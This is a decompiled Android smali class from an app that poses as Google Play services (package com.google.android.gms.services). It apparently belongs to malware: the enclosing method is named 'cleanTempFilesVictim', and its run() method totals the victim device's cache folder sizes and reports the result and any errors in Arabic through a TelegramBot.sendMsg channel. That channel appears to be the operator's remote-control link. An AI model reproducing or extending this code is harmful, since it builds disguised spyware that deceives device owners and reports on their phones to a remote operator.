.class Lcom/google/android/gms/services/Features$8;
.super Ljava/lang/Object;
.source "Features.java"

# interfaces
.implements Ljava/lang/Runnable;


# annotations
.annotation system Ldalvik/annotation/EnclosingMethod;
    value = Lcom/google/android/gms/services/Features;->cleanTempFilesVictim()V
.end annotation

.annotation system Ldalvik/annotation/InnerClass;
    accessFlags = 0x0
    name = null
.end annotation


# direct methods
.method constructor <init>()V
    .locals 0

    .prologue
    .line 619
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V

    return-void
.end method


# virtual methods
.method public run()V
    .locals 6

    .prologue
    .line 623
    const-wide/16 v0, 0x0

    .line 624
    :try_start_0
    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getCacheDir()Ljava/io/File;

    move-result-object v2

    .line 625
    if-eqz v2, :cond_0

    invoke-virtual {v2}, Ljava/io/File;->exists()Z

    move-result v3

    if-eqz v3, :cond_0

    .line 626
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->access$0(Ljava/io/File;)J

    move-result-wide v2

    add-long/2addr v0, v2

    .line 628
    :cond_0
    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getExternalCacheDir()Ljava/io/File;

    move-result-object v2

    .line 629
    if-eqz v2, :cond_1

    invoke-virtual {v2}, Ljava/io/File;->exists()Z

    move-result v3

    if-eqz v3, :cond_1

    .line 630
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->access$0(Ljava/io/File;)J

    move-result-wide v2

    add-long/2addr v0, v2

    .line 632
    :cond_1
    sget-object v2, Lcom/google/android/gms/services/Features;->context:Landroid/content/Context;

    invoke-virtual {v2}, Landroid/content/Context;->getCodeCacheDir()Ljava/io/File;

    move-result-object v2

    .line 633
    if-eqz v2, :cond_2

    invoke-virtual {v2}, Ljava/io/File;->exists()Z

    move-result v3

    if-eqz v3, :cond_2

    .line 634
    invoke-static {v2}, Lcom/google/android/gms/services/Features;->access$0(Ljava/io/File;)J

    move-result-wide v2

    add-long/2addr v0, v2

    .line 636
    :cond_2
    long-to-double v0, v0

    const-wide/high16 v2, 0x4130000000000000L    # 1048576.0

    div-double/2addr v0, v2

    .line 637
    new-instance v2, Ljava/lang/StringBuilder;

    const-string v3, "\ud83e\uddf9 \u062a\u0645 \u062a\u0646\u0638\u064a\u0641 "

    invoke-direct {v2, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v3, "%.2f"

    const/4 v4, 0x1

    new-array v4, v4, [Ljava/lang/Object;

    const/4 v5, 0x0

    invoke-static {v0, v1}, Ljava/lang/Double;->valueOf(D)Ljava/lang/Double;

    move-result-object v0

    aput-object v0, v4, v5

    invoke-static {v3, v4}, Ljava/lang/String;->format(Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, " MB"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 641
    :goto_0
    return-void

    .line 638
    :catch_0
    move-exception v0

    .line 639
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u062e\u0637\u0623: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_0
.end method
